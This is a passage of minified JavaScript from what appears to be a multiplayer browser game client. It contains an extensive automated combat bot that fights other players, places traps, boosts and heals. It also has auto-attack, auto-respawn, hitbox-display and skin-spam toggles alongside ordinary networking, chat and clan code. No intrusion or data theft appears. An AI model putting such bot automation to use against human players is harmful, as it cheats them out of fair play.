            let T = Math.max(84, Math.min(128, J.dist * .62)), D = J.target.x - botBatTrapNx * T, C = J.target.y - botBatTrapNy * T,
                E = D - A.x, u = C - A.y, I = Math.hypot(E, u) || 1;
            R = E / I, S = u / I
        } else if (F) {
            let botTrappedSpikeMode = botPlaceHoldType === "spike" && Q < botPlaceHoldUntil;
            if (enemyOnOwnTrap) {
                let T = W0 ? W0.x : J.target ? J.target.x : A.x, D = W0 ? W0.y : J.target ? J.target.y : A.y,
                    C = A.x - T, E = A.y - D, u = Math.hypot(C, E) || 1, I = C / u, P = E / u, X = -P, U = I,
                    L = botTrapRingBias >= 3 ? 1 : botTrapRingBias <= -3 ? -1 : botTrapSpikeStep % 2 === 0 ? 1 : -1,
                    O = Math.max(84, Math.min(108, 96 - botSpikeLearn * 2)),
                    b0 = O + 34, b1 = O + 14;
                if (u < O) R = I * .82 + X * L * .68, S = P * .82 + U * L * .68; else if (u > b0) R = -I * .55 + X * L, S = -P * .55 + U * L; else if (u > b1) R = X * L + -I * .32, S = U * L + -P * .32; else R = X * L, S = U * L;
                if (trapRingForceRanged && J.dist < 210 && botPlaceHoldType !== "spike") {
                    let T = botStrafe >= 0 ? 1 : -1;
                    R = -M * .74 + N * .22 * T, S = -N * .74 - M * .22 * T
                }
                if (trapSniperPhase && (botPlaceHoldType === "sniper" || trapSniperCanPlace)) {
                    let T = botStrafe >= 0 ? 1 : -1;
                    R = -M * .36 + N * .2 * T, S = -N * .36 - M * .2 * T
                }
                let botSpikePlaceSoon = botTrappedSpikeMode && Q + 110 >= botPlaceHoldUntil,
                    botSniperComboActive = botFightAction === "sniper" || botFightAction === "musket" || trapSniperPhase || trapSniperNeedMusket,
                    botRingWeaponMode = !botHealingNow && !botSpikePlaceSoon && !botSniperComboActive;
                if (botRingWeaponMode) {
                    let botRingBatHold = Q < botBatKnockUntil && J.dist < 180,
                        botUseBatRing = botRingBatHold || canUseBatUtility && J.dist < 150 && Math.random() < .08;
                    if (botUseBatRing) {
                        botSelectBatKnock();
                        if (!botRingBatHold) botLastBatAt = Q, botBatKnockUntil = Q + 170;
                        if (canSwordSwingNow) l.Space = !0;
                        if (botFightAction === "spike") botFightAction = "bat"
                    } else {
                        e6(sY.Digit2), botSelectPreferredSword();
                        if (canSwordSwingNow) l.Space = !0;
                        if (botFightAction === "spike") botFightAction = "sword";
                        if (u > O + 10) R = -I * .62 + X * L * .24, S = -P * .62 + U * L * .24; else if (u < O - 8) R = I * .46 + X * L * .2, S = P * .46 + U * L * .2; else R = X * L * .38 + -I * .22, S = U * L * .38 + -P * .22
                    }
                }
            } else if (!botTrappedSpikeMode) {
                let T = 72, D = 108;
                if (J.dist > D) R = M, S = N; else if (J.dist < T) R = -M * .6, S = -N * .6; else R = M * .35, S = N * .35
            } else {
                let T = W0 ? W0.x : J.target ? J.target.x : A.x, D = W0 ? W0.y : J.target ? J.target.y : A.y,
                    C = A.x - T, E = A.y - D, u = Math.hypot(C, E) || 1, I = C / u, P = E / u, X = -P, U = I,
                    L = botTrapSpikeStep % 2 === 0 ? 1 : -1, O = Math.max(165, 190 - botCombatLearn * 2), b0 = O + 56;
                if (ownSpikeNearby >= 3) R = I, S = P; else if (u < O) R = I, S = P; else if (u > b0) R = X * L + -I * .42, S = U * L + -P * .42; else R = X * L, S = U * L
            }
        } else if (botPlaceHoldType === "trap" && Q < botPlaceHoldUntil) {
            let T = Math.max(88, trapPlaceDist - 22), D = trapPlaceDist + 14;
            if (J.dist > D) R = M, S = N; else if (J.dist < T) R = -M * .35, S = -N * .35; else R = M * .2, S = N * .2
        } else if (Q < botBoostRideUntil) {
            if (Q < botBoostPadUntil) {
                let T = botBoostPadX - A.x, D = botBoostPadY - A.y, C = Math.hypot(T, D) || 1;
                if (C > 18) R = T / C, S = D / C, botBoostPadLockMove = !0; else botBoostPadUntil = 0
            }
            if (Q >= botBoostPadUntil) if (J) {
                let T = botBoostInFrontOfTarget(J, 20), D = Math.max(62, boostComboDist * 0.45);
                if (J.dist <= boostComboDist && (T || J.dist <= D)) botBoostRideUntil = 0, botBoostPadUntil = 0; else {
                    let C = botLeadDirection(J, Q, !0), E = botBoostRideX * .4 + C.x * .6, u = botBoostRideY * .4 + C.y * .6,
                        I = botNormalizeVec(E, u, C.x, C.y), P = botBoostFrontDirection(J, I.x, I.y);
                    I = P;
                    if (botWouldEnterWater(I.x, I.y, 92)) {
                        let X = botPathfindDirection(I.x, I.y, M, N), U = botNormalizeVec(X.x, X.y, I.x, I.y);
                        I = U
                    }
                    R = I.x, S = I.y, botBoostRideX = I.x, botBoostRideY = I.y
                }
            } else {
                let T = botLeadDirection(J, Q, !0), D = botBoostRideX * .4 + T.x * .6, C = botBoostRideY * .4 + T.y * .6,
                    E = botNormalizeVec(D, C, T.x, T.y);
                if (botWouldEnterWater(E.x, E.y, 92)) {
                    let u = botPathfindDirection(E.x, E.y, M, N), I = botNormalizeVec(u.x, u.y, E.x, E.y);
                    E = I
                }
                R = E.x, S = E.y, botBoostRideX = E.x, botBoostRideY = E.y
            }
        } else if (Math.abs(combatPush) > 0.001 && J.dist > 90) R = M * (1 + combatPush), S = N * (1 + combatPush);
        if (botBoostAimLock) {
            let T = botNormalizeVec(botBoostAimX, botBoostAimY, M, N);
            R = T.x, S = T.y, botMovePrefX = R, botMovePrefY = S, botBoostPadLockMove = !0
        }
        if (botBodyguardActive) {
            let T = botBodyguardFollowVector(botBodyguardProtectTarget, Q), D = Math.max(0, Number(T && T.dist) || 0),
                C = !!(J && J.target && !J.target.isDead && (Number(J.target.id) === Number(botBodyguardThreatId) || Number(J.target.id) === Number(botBodyguardAggressorId))),
                E = !!(C && (Q - botBodyguardThreatSeenAt <= 2200 || Q <= botBodyguardAggressorUntil + 320));
            if (E) botBodyguardFreeChaseUntil = Math.max(botBodyguardFreeChaseUntil, Q + 1200);
            let u = 220, I = 300, P = !!(J && Q < botBodyguardFreeChaseUntil && (E || !A.clanName));
            if (P && D > I) P = !1, botBodyguardFreeChaseUntil = 0;
            if (P && T && D > u && Math.abs(T.nx) + Math.abs(T.ny) > .01) {
                let X = Math.max(.2, Math.min(.92, (D - u) / Math.max(1, I - u))),
                    U = R * (1 - X) + T.nx * X, L = S * (1 - X) + T.ny * X, O = botNormalizeVec(U, L, T.nx, T.ny);
                R = O.x, S = O.y, botMovePrefX = O.x, botMovePrefY = O.y;
                if (D > I - 10 && botPlaceHoldType === "boost") botPlaceHoldType = "", botPlaceHoldUntil = 0
            }
            if (!P && T) {
                let X = D;
                if (X > 92 && Math.abs(T.nx) + Math.abs(T.ny) > .01) {
                    R = T.nx, S = T.ny, botMovePrefX = R, botMovePrefY = S, botBoostPadLockMove = !1, botBoostAimLock = !1;
                    if (botPlaceHoldType === "boost") botPlaceHoldType = "", botPlaceHoldUntil = 0
                } else if (Math.abs(T.nx) + Math.abs(T.ny) > .01) {
                    let U = X < 22 ? .95 : X < 34 ? .88 : X < 48 ? .74 : X < 70 ? .55 : .42,
                        L = R * (1 - U) + T.nx * U, O = S * (1 - U) + T.ny * U, b0 = botNormalizeVec(L, O, T.nx, T.ny);
                    R = b0.x, S = b0.y, botMovePrefX = b0.x, botMovePrefY = b0.y
                }
            }
        }
        let P = Math.hypot(R, S) || 1;
        R /= P, S /= P;
        if (botBoostPadLockMove) botMovePrefX = R, botMovePrefY = S;
        let botAimXNow = botBoostPadLockMove || Q < botBoostRideUntil ? R : M, botAimYNow = botBoostPadLockMove || Q < botBoostRideUntil ? S : N;
        y7(Math.atan2(botAimYNow, botAimXNow));
        if (q) {
            botSetMove(R, S, !1, botMovePrefX, botMovePrefY, botBoostPadLockMove)
        } else if (K) {
            botSetMove(R, S, !1, botMovePrefX, botMovePrefY, botBoostPadLockMove)
        } else if (B) {
            botSetMove(R, S, !1, botMovePrefX, botMovePrefY, botBoostPadLockMove), canSwordSwingNow && (l.Space = !0)
        } else botSetMove(R, S, !1, botMovePrefX, botMovePrefY, botBoostPadLockMove);
        let botDeathWaterStep = botWouldEnterWater(R, S, 94), botDeathStuckStep = !!(botStuckSince && Q - botStuckSince > (A.isSnow ? 820 : 560));
        botRecordPvpAction(Q, botFightAction, botFightLearnContext, J);
        botRecordDeathStep(Q, J, botFightAction, {
            inTrap: !!botSelfTrapped,
            enemyTrapped: !!F,
            explosive: !!(botExplosiveStaticDanger || botEnemyExplosiveDanger),
            stuck: botDeathStuckStep,
            water: botDeathWaterStep,
            holdingFood: !!botHoldingFood
        });
        botLearnFromFight(Q, J, botFightLearnContext, botFightAction, enemyStyleKey);
        nJ();
        return
    }
    if (J) {
        if (A.item && A.item.isFood && !botHealingNow) {
            if (botTrapBlockingSelf) botSelectBreakTool(); else e6(sY.Digit2), botSelectPreferredSword()
        }
        let Y = A.skin && A.skin.viewScale === 2 ? 1.2 : 1,
            $ = Math.hypot(v.SCREEN_WIDTH_REF * Y, v.SCREEN_HEIGHT_REF * Y) / 4,
            H0 = pvpBotEnabled || Q < botForcedPvpUntil, F0 = botOwnSpikeCountNearSelf(170), G0 = botOwnTrapCountNearSelf(185),
            q0 = !!botNearestTrapToEnemy(J, 95), K0 = q0 || F0 > 0 || G0 > 0,
            B0 = botSpikeLearn * .55 + botTrapLearn * .55 + botBoostSpikeLearn * .32 + botCombatLearn * .14,
            W0 = B0 >= 6 || B0 >= -3 && Math.random() < Math.max(0.05, Math.min(0.42, 0.14 + B0 * 0.01)),
            botTrackBoostDist = Math.max(130, Math.min(v.SCREEN_WIDTH_REF * Y, v.SCREEN_HEIGHT_REF * Y) / 6),
            botTrackBoostMinDist = Math.max(120, botTrackBoostDist - 8),
            botTrackBoostWanted = !!(botTrackedEnemyId !== -1 || botBountyHuntActive || J.dist > 240),
            botLegacyTrackBoost = H0 && K0 && W0 && !botHealingNow && botCanAfford("Booster") && J.dist >= botTrackBoostMinDist && J.dist >= $ && botBoostCooldownReady(Q, A.isSnow ? 760 : 620) && botPathClearToTarget(J, Math.min(560, Math.max(260, J.dist - 30))) && botBoostOpenSpaceOk(J, $),
            botDirectTrackBoost = H0 && botTrackBoostWanted && !botHealingNow && botCanAfford("Booster") && J.dist >= botTrackBoostMinDist && J.dist >= botTrackBoostDist && botBoostCooldownReady(Q, A.isSnow ? 620 : 460) && botPathClearToTarget(J, Math.min(620, Math.max(260, J.dist - 20))) && botBoostOpenSpaceOk(J, botTrackBoostDist),
            botNNFallbackBoost = botNNFightLive ? Number(botNNFightLive.actions.boost || 0) : 0,
            botNNFallbackSword = botNNFightLive ? Number(botNNFightLive.actions.sword || 0) : 0,
            botNNFallbackHeal = botNNFightLive ? Number(botNNFightLive.actions.heal || 0) + Number(botNNFightLive.actions.food || 0) * .72 : 0,
            botNNDrivenBoost = !!(botNNFightLive && botNNFallbackBoost > .34 && !botHealingNow && botCanAfford("Booster") && J.dist >= botTrackBoostMinDist && botBoostCooldownReady(Q, A.isSnow ? 680 : 520) && botPathClearToTarget(J, Math.min(620, Math.max(260, J.dist - 18))) && botBoostOpenSpaceOk(J, botTrackBoostDist)),
            botBoostTriggerDist = botDirectTrackBoost ? botTrackBoostDist : $,
            H = botLegacyTrackBoost || botDirectTrackBoost || botNNDrivenBoost;
        if (H) {
            let F = botLeadDirection(J, Q, !0), G0 = J.target ? botNormalizeVec(J.target.x - A.x, J.target.y - A.y, F.x, F.y) : botNormalizeVec(F.x, F.y, J.nx, J.ny),
                G = botNormalizeVec(G0.x * .86 + F.x * .14, G0.y * .86 + F.y * .14, G0.x, G0.y),
                q = botBoostSpikeRisk(G.x, G.y, Math.min(620, Math.max(300, J.dist + 90))),
                K = Math.max(0.35, 1.8 - Math.max(0, botBoostSpikeLearn) * 0.08);
            if (q > K + .35) {
                let B = botPathfindDirection(G.x, G.y, J.nx, J.ny), W = botNormalizeVec(B.x, B.y, G.x, G.y);
                G = W
            }
            G = botBoostFrontDirection(J, G.x, G.y);
            if (botPlaceHoldType !== "boost") botPlaceHoldType = "boost", botPlaceHoldUntil = Q + 130, y7(Math.atan2(G.y, G.x)), botSelectBoostSlot(botPreferredBoostItem()); else if (J.dist < botTrackBoostMinDist) botPlaceHoldType = "", botPlaceHoldUntil = 0; else if (Q >= botPlaceHoldUntil) {
                let B = Math.max(520, Math.min(1050, Math.floor((J.dist - botBoostTriggerDist) * 2.4)));
                y7(Math.atan2(G.y, G.x)), botSelectBoostSlot(botPreferredBoostItem()), l.Space = !0, botRecordBoostUse(Q), botBoostRideUntil = Q + B, botBoostRideX = G.x, botBoostRideY = G.y, botBoostPadX = A.x + G.x * 94, botBoostPadY = A.y + G.y * 94, botBoostPadUntil = Q + 520, botBoostSpikeEvalUntil = Q + 980, botBoostSpikeEvalStartHealth = A.health || 1, botPlaceHoldType = "", botPlaceHoldUntil = 0, e6(sY.Digit3)
            }
            botRecordPvpAction(Q, "boost", "pvp", J);
            y7(Math.atan2(G.y, G.x)), botSetMove(G.x, G.y, !1, G.x, G.y, !0), nJ();
            return
        }
        let botFallbackAction = botHoldingFood && !botHealingNow ? "food" : botHealingNow ? "heal" : "sword";
        if (botNNFightLive) if (botCanHealNow && (A.health || 1) < .92 && botNNFallbackHeal > botNNFallbackSword + .18) botFallbackAction = botHoldingFood ? "food" : "heal"; else if (botNNFallbackSword > botNNFallbackHeal + .24) botFallbackAction = "sword";
        if ((botFallbackAction === "heal" || botFallbackAction === "food") && botCanHealNow && !botHoldingFood) {
            botSelectItem(botPreferredFoodItem(A.health || 1, botInFight, !1));
            e6(sY.KeyQ)
        }
        if (botFallbackAction === "sword") {
            e6(sY.Digit2);
            botSelectPreferredSword();
            if (J.dist < 245) l.Space = !0
        }
        botRecordPvpAction(Q, botFallbackAction, "pvp", J);
        y7(Math.atan2(J.dy, J.dx)), botSetMove(J.nx, J.ny, !1, J.nx, J.ny);
        nJ();
        return
    }
    if (Q - botWanderUpdatedAt > 2400) {
        botWanderUpdatedAt = Q;
        let Y = Math.random() * Math.PI * 2;
        botWanderX = Math.cos(Y), botWanderY = Math.sin(Y)
    }
    botSetMove(botWanderX, botWanderY, !1), nJ()
}

function startBotControl() {
    if (botControlLoop) return;
    botWanderUpdatedAt = 0;
    botResetScreenVision();
    botControlLoop = setInterval(botTick, 0)
}

function stopBotControl() {
    if (botControlLoop) clearInterval(botControlLoop), botControlLoop = null;
    if (botDeathClanJoinTimer) clearTimeout(botDeathClanJoinTimer), botDeathClanJoinTimer = null;
    if (botBoostTempAutoAttack) botSetAutoAttack(!1), botBoostTempAutoAttack = !1;
    botWaterTrackingBypass = !1, botWaterFightAvoid = !1;
    botDangerTypeDecayAt = 0;
    botLastX = botLastY = null, botLastPosAt = 0, botStuckSince = 0, botInTrapSince = 0, botInTrapWasBig = !1, botUnstuckUntil = 0;
    botRoutine = "none", botSitUntil = 0, botPostUntil = 0, botTrapX = botTrapY = null, botTrapExpectedX = botTrapExpectedY = null, botTrapDecision = null, botTrapSeekUntil = 0;
    botPrevHealth = 1, botForcedPvpUntil = 0, botPlaceHoldType = "", botPlaceHoldUntil = 0, botTrackedEnemyId = -1, botTrackedEnemyX = 0, botTrackedEnemyY = 0, botTrackedLostUntil = 0, botTrackedEnemyAt = 0, botTrackedEnemyVx = 0, botTrackedEnemyVy = 0, botAimSmoothX = 0, botAimSmoothY = 0, botSpikeEvalUntil = 0, botSpikeEvalTargetId = -1, botSpikeEvalTargetHealth = 1, botSpikeEvalContext = "", botTrapEvalUntil = 0, botTrapEvalTargetId = -1, botTrapEvalTargetHealth = 1, botTrapEvalContext = "", botMusketEvalUntil = 0, botMusketEvalTargetId = -1, botMusketEvalTargetHealth = 1, botMusketEvalContext = "", botMusketEvalDist = 0, botMusketShotAt = 0, botMusketFailStreak = 0, botHealEvalUntil = 0, botHealEvalStartHealth = 1, botHealEvalThreat = !1, botLastHealActionAt = 0, botLastHealPulseAt = 0, botForceHealUntil = 0, botDangerLastHealth = 1, botDangerLastDamageAt = 0, botFightTargetId = -1, botFightPrevEnemyHealth = 1, botFightPrevSelfHealth = 1, botFightLastLearnAt = 0, botFightUnderperformSince = 0, botFightLastPenaltyAt = 0, botFightMistakeLearnAt = 0, botFightSuccessStreak = 0, botFightFailStreak = 0, botLastTrapHealAt = 0, botLastBoostAt = 0, botBoostCooldownUntil = 0, botBoostUsedOnce = !1, botBoostRideUntil = 0, botBoostRideX = 0, botBoostRideY = 0, botBoostPadX = 0, botBoostPadY = 0, botBoostPadUntil = 0, botBoostSpikeEvalUntil = 0, botBoostSpikeEvalStartHealth = 1, botMultiThreatId = -1, botMultiThreatSwitchAt = 0, botLastBatAt = 0, botBatKnockUntil = 0, botLastTrapSwordAt = 0, botTrapRingLock = "", botTrapRingLockTargetId = -1, botTrapSniperPlan = !1, botTrapSniperTargetId = -1, botTrapSniperPlaced = 0, botLastTrapSniperAt = 0, botBoostTempAutoAttack = !1, botLastResTotal = 0, botLastResZeroDeathAt = 0, botRejoinAfterFight = !1, botRejoinTargetId = -1, botRejoinPendingSince = 0, botRejoinOutRangeSince = 0, botLastSpikeCirclePenaltyAt = 0, botLastEmpEquipAt = 0, botLastEmpFallbackAt = 0, botLastEyeEquipAt = 0, botLastEyeLearnAt = 0, botHadRangedThreat = !1, botOwnTraps = [], botOwnSpikes = [], botSaid1v1To = Object.create(null), botLastBotChatAt = 0, botLastClanLeaveAt = 0, botLastClanKickAt = 0, botFightUtilityTargetId = -1, botFightTrapCount = 0, botFightSpikeCount = 0, botRecentTargets = Object.create(null), botWasAlive = !1;
    botContinuousDamageTargetId = -1, botContinuousDamageUntil = 0, botContinuousDamageAccum = 0, botContinuousDamageStreak = 0, botContinuousDamageLastAt = 0, botContinuousDamageRewardAt = 0;
    botLastEyeUnequipAt = 0, botEyeScanUntil = 0, botEnemyTrapMemory = Object.create(null), botPostTrapSwordUntil = 0;
    botEnemyNoHealSince = 0, botEnemyNoHealTargetId = -1, botEnemyNoHealConfirmedUntil = 0;
    botDeathTrace = [], botLastDeathTraceAt = 0, botDeathMemorySweepAt = 0;
    botActionPending = [], botActionLastRecordAt = 0, botActionLastRecordKey = "";
    botMinimaxCache = Object.create(null), botMinimaxCacheAt = 0, botMinimaxSweepAt = 0, botMinimaxLastDecision = null, botMinimaxLastDecisionAt = 0, botMinimaxLastTrainAt = 0, botMinimaxLiveEvalKey = "", botMinimaxLiveEvalAt = 0, botMinimaxLiveEvalResult = null;
    botResetTrainTarget();
    botResetScreenVision();
    botSaveSpikeMemory();
    botKeyReset(), nJ()
}

function D0() {
    if (OQ) return;
    mQ = 0, OQ = setInterval(() => {
        if (!A) return;
        let J = new Uint8Array(2);
        J[0] = z.iChangeSkin, J[1] = mQ, w(J), mQ = (mQ + 1) % 12
    }, 50)
}

function v5() {
    if (OQ) clearInterval(OQ), OQ = null
}

if (S.clownMode) D0();
if (S.autoHeal) L8();
if (S.botControl) startBotControl();
var t6 = ["KeyF", "KeyW", "KeyA", "KeyS", "KeyD", "ArrowLeft", "ArrowRight", "ArrowUp", "ArrowDown", "Space", "mouse0", "ShiftLeft", "ShiftRight", "mouse2", "KeyF"],
    cQ = !1, DJ = document.querySelector(".chat-input");

function rJ() {
    DJ.classList.remove("show"), L0.classList.remove("active"), DJ.blur()
}

function u5() {
    if (DJ.classList.contains("show")) return rJ(), rJ(), !0;
    if ($Y || (l6(), nJ()), DJ.classList.add("show"), L0.classList.add("active"), !$Y) DJ.focus()
}

DJ.maxLength = v.MAX_CHAT_LENGTH;
L0.onclick = function () {
    u5()
};
var iY = !1;

function yQ(J) {
    return !(J instanceof Event && J.isTrusted)
}

function y5(J) {
    if (!yQ(J)) if (J.code !== "Escape" || J.type !== "keydown") if (J.keyCode !== 13 || J.type !== "keydown") document.activeElement !== document.body || p5(J.code, J.type === "keydown"); else {
        if (document.activeElement === BQ) return void VY.click(r);
        if (document.activeElement === RY) return void S5.click(r);
        if (pJ.classList.contains("show")) return;
        if (o.style.display === "") T5.click(r); else if (SJ.style.display === "") E5.click(r); else if (u5()) {
            let Q = DJ.value.trim().slice(0, v.MAX_CHAT_LENGTH);
            if (Q) w(new Uint8Array([z.iChat, ...new TextEncoder().encode(Q)]));
            DJ.value = "", rJ()
        }
    } else if (GJ.classList.contains("show")) aJ(); else iJ(), rJ(), KQ(), R0(), z0(), K0(), cJ(), kJ()
}

function e6(J) {
    let Q = WY.children[J];
    if (Q) {
        if (Q.classList.contains("item") || (Q = Q.querySelector(":scope > .item")), Q) Q.click(r)
    }
}

function wY(J, Q, Y, $) {
    for (let H = 0; H < $; H++) {
        let F = Math.random() * Math.PI * 2, G = (1 - Math.random() * H / $) * Y, q = J + Math.cos(F) * G,
            K = Q + Math.sin(F) * G, B = 70 * (0.5 * Math.random() + 0.5);
        JY.push({
            t: -1 * Math.random() - H / $ * 0.2,
            col: "#fff",
            x: q,
            y: K,
            r: B,
            xx: q + (2 * Math.random() - 1) * B,
            yy: K + (2 * Math.random() - 1) * B
        })
    }
}

var mJ = S.autoRespawn;
document.addEventListener("keydown", y5);
document.addEventListener("keyup", y5);

function p5(J, Q) {
    if (Q) l[J] = !0; else if (l[J]) {
        if (delete l[J], J === "KeyP") IQ = !IQ, _J("Show Hitbox", IQ); else if (J === "KeyL") AQ = !AQ, localStorage.nightMode = AQ, _J("Night Mode", AQ); else if (J === "KeyN") iQ = !iQ, _J("Clan Chats", iQ); else if (J === "Comma") mJ = !mJ, S.autoRespawn = mJ, _J("Auto Respawn", mJ); else if (J === "KeyT" || J === "KeyY") {
            if (wJ[0]) wJ[0].children[J === "KeyT" ? 1 : 2].click(r)
        } else if (J === "KeyJ") I0.click(r); else if (J === "KeyH") M0.click(r); else if (J === "KeyM") j0.classList.toggle("hover"); else if (J === "KeyE") cQ = !cQ, _J("Auto Attack", cQ), nJ(); else if (J === "KeyF") iY = !iY; else if (J === "KeyO") {
            if (S.clownMode = !S.clownMode, S.clownMode) D0(); else v5();
            HJ(), _J("Clown Mode", S.clownMode)
        } else if (J === "KeyX") {
            if (bJ) bJ.dispose(), bJ = null; else if (A) bJ = O("Pointer locked. Press X to disable.", !1)
        } else if (sY[J] !== void 0) e6(sY[J])
    }
    if (Array.isArray(t6) && t6.includes(J)) nJ()
}

function x5(J) {
    aQ = J, aY = !0;
    let Q = new Uint8Array(2);
    Q[0] = z.iChangeItem, Q[1] = J, w(Q)
}

function nJ() {
    if (!A) return;
    let J = (l.KeyW || l.ArrowUp ? 1 : 0) | (l.KeyS || l.ArrowDown ? 2 : 0) | (l.KeyA || l.ArrowLeft ? 4 : 0) | (l.KeyD || l.ArrowRight ? 8 : 0),
        Q = cQ || l.Space || l.mouse0 ? 16 : 0, Y = J && (l.ShiftLeft || l.ShiftRight) ? 32 : 0,
        $ = l.mouse2 || iY ? 64 : 0;
    w(o0(J, Q, Y, $))
}

var cY = document.querySelector(".colors");
for (let J = 0; J < xJ.length; J++) {
    let Q = document.createElement("div");
    Q.className = "color", Q.style.backgroundColor = xJ[J], Q.onclick = function () {
        let Y = cY.querySelector(".active");
        if (Y) Y.classList.remove("active");
        this.classList.add("active"), HQ = J, localStorage.color = J
    }, cY.appendChild(Q)
}
var HQ = parseInt(localStorage.color);
if (isNaN(HQ) || HQ >= xJ.length) HQ = 0;
cY.children[HQ].click(r);
var WQ = document.querySelector(".grid"), C0 = document.querySelector(".connecting"), h, J7, aY = !1, aQ = -1;

function _Y(J) {
    if (!Array.isArray(_)) _ = [];
    eY = !1, _.length = 0, S0.innerHTML = "", lY = 0, rY = 0, C0.classList.add("show"), WQ.classList.remove("show"), O0(), console.log("Connecting to " + J + "..."), h = new WebSocket(J), h.binaryType = "arraybuffer", h.onopen = Q7, h.onmessage = I7, h.onclose = $6
}

function O0() {
    if (h) {
        h.onopen = h.onmessage = h.onclose = null;
        try {
            h.close()
        } catch (J) {
        }
        h = null
    }
}

function d5() {
    $Q.style.display = "none"
}

function Q7() {
    console.log("Connected!"), d5(), Y7()
}

function w(J) {
    if (h && h.readyState === WebSocket.OPEN) {
        let Q = new Uint8Array(J.buffer || J);
        if (MY) Q = d0(Q, m5);
        h.send(Q)
    }
}

var m5 = 0;

function Y7() {
    let J = S.token, {buffer: Q, key: Y} = x0(J);
    w(Q), m5 = Y
}

var SQ, A, LJ = {}, jJ = [], tY, AJ;

function $7(J, Q, Y = !1) {
    if (O0(), gJ.style.display = hJ.style.display = SJ.style.display = "none", o.style.display = "", o.innerHTML = "", o.appendChild(mY), w6.setAttribute("stroke", J), b6.setAttribute("stroke", Q), Y) o.style.background = "#000";
    mY.style.display = ""
}

document.querySelector(".reload-btn").onclick = function () {
    location.reload()
};
var H7 = document.querySelector(".killer");

function F7() {
    if (AJ = LJ[tY], AJ) H7.setAttribute("stroke", AJ.nick || "Unknown"), tY = null, AJ.isPlayer || (AJ = null)
}

var o5 = !0, ZQ = 0, UQ = 0, VQ = 0, vJ = 0, eY = !1, bY = 0, _ = [], W7 = gQ.querySelector(".food-count"),
    Z7 = gQ.querySelector(".wood-count"), U7 = gQ.querySelector(".stone-count"), V7 = gQ.querySelector(".gold-count");

function a0() {
    D(Z7, WJ(ZQ)), D(W7, WJ(UQ)), D(U7, WJ(VQ)), D(V7, WJ(vJ))
}

function D(J, Q) {
    J.setAttribute("stroke", Q)
}

var B7 = document.querySelector(".player-count"), S0 = document.querySelector(".scores");

function N7(J) {
    return J
}

function G7(J) {
    return J < 0.01 ? "0" : (J = Math.round(J)) >= 1e6 ? parseFloat((J / 1e6).toFixed(2)) + "m" : J >= 1000 ? parseFloat((J / 1000).toFixed(1)) + "k" : J
}

function q7(J, Q, Y, $) {
    let H = document.createElement("div");
    H.className = "progress";
    let F = document.createElement("div");
    F.className = "bar", H.appendChild(F);
    let G = document.createElement("span");
    H.appendChild(G), S0.appendChild(H), H.setAttribute("style", "--color:" + Y);
    let q = {nick: J, cleanedNick: N7(J), score: Q, percent: 0, el: H, barEl: F, nameEl: G};
    q.index = _.length, q.update = function () {
        this.nameEl.setAttribute("stroke", (this.nick ? this.nick + " - " : "") + G7(this.score)), this.barEl.style.width = this.percent + "%"
    }, q.update(), _.push(q)
}

function K7(J) {
    if (_.length === 0) return;
    let Q = _[0];
    Q.percent = 100;
    for (let Y = 1; Y < _.length; Y++) {
        let $ = _[Y];
        $.percent = 100 * Math.min(1, Q.score === 0 ? 1 : $.score / Q.score), S0.appendChild($.el)
    }
}

var z7 = 0, _Q = [], l5 = 0, ZY = 0, X0 = document.querySelector(".kill-count span");

function _0() {
    D(X0, WJ(ZY))
}

var J0 = document.querySelector(".spectator-count"), R7 = J0.querySelector("span");

function t0(J) {
    if (J === 0) J0.style.display = "none"; else J0.style.display = "";
    D(R7, WJ(J))
}

function WJ(J) {
    return J.toLocaleString("en-US")
}

var I0 = document.querySelector(".clan-btn"), P7 = document.querySelector(".dialog-close");
P7.onclick = function () {
    iJ()
};
var E0 = document.querySelector(".dialog"), r5 = document.querySelector(".dialog-title"),
    i = document.querySelector(".dialog-content");
I0.onclick = function () {
    this.classList.toggle("active"), E0.classList.toggle("show"), KQ(), cJ(), kJ(), aJ()
};
var UY = document.querySelector(".leave-clan");

function Q0(J, Q) {
    J[Q ? "setAttribute" : "removeAttribute"]("disabled", "true")
}

function n5(J) {
    return [UQ, ZQ, VQ, vJ][J]
}

UY.onclick = function () {
    Q0(UY, !0), w(new Uint8Array([z.iClanLeave])), fQ(!1)
};
var a = {}, bQ = document.querySelector(".gift"), L7 = document.querySelector(".gift-btn");
L7.onclick = function (J) {
    if (yQ(J)) return;
    let Q = {};
    for (let $ = 0; $ < qJ.length; $++) {
        let H = qJ[$], F = parseInt(bQ.querySelector("." + H + "-input").value) || 0;
        if (F > 0) {
            if (F > n5($)) return O("Not enough " + H);
            Q[H[0]] = F
        }
    }
    if (Object.keys(Q).length === 0) return void O("Gift can't be empty.");
    let Y = _5(i, XQ);
    if (Y === -1) return O("Member not found."), O("Member not found."), AY();
    w(m0(Y, Q)), O("Sent gift")
};
var j7 = bQ.querySelector(".item-counts");
a5(j7);
var A7 = [0, 0, 0, 0], jY = document.querySelector(".storage"), s5 = jY.querySelector(".dialog-close"),
    i5 = jY.querySelector(".storage-inputs");
a5(i5);
var M7 = jY.querySelector(".storage-balance");
A0(M7);
var D7 = document.querySelector(".withdraw-btn"), C7 = document.querySelector(".deposit-btn");

function c5(J) {
    if (!m) return;
    let Q = J === z.iDeposit, Y = [];
    for (let $ = 0; $ < qJ.length; $++) {
        let H = qJ[$], F = parseInt(i5.querySelector("." + H + "-input").value) || 0;
        if (!(Q ? F <= n5($) : F <= A7[$])) return void O("Not enough " + H + (Q ? "" : " in bank."));
        Y.push(F)
    }
    if (Y.every(($) => $ === 0)) return O("Amount is empty");
    w(IY(J, ...Y))
}

function kJ() {
    s5.click(r)
}

function a5(J) {
    for (let Q = 0; Q < qJ.length; Q++) {
        let Y = qJ[Q], $ = document.createElement("div");
        $.className = "item-count";
        let H = document.createElement("input");
        H.type = "number", H.className = Y + "-input", H.placeholder = "Enter amount...";
        let F = document.createElement("div");
        F.className = "item-icon", LY(F, Y === "gold" ? V.goldStone : V[Y]), $.appendChild(F), $.appendChild(H), J.appendChild($)
    }
}

var XQ;
D7.onclick = function () {
    c5(z.iWithdraw)
};
C7.onclick = function () {
    c5(z.iDeposit)
};
s5.onclick = function () {
    jY.classList.remove("show"), m = null
};

function O7(J, Q) {
    let Y = document.createElement("div");
    Y.className = "slot", Y.playerName = $0(Q), Y.playerId = J;
    let $ = document.createElement("span");
    D($, Y.playerName), Y.appendChild($);
    let H = document.createElement("div");
    H.className = "btn gift-btn", H.innerHTML = '<span stroke="GIFT"></span>', Y.appendChild(H), Y.giftEl = H, H.onclick = function () {
        let Z = i.querySelector(".gift-btn.active");
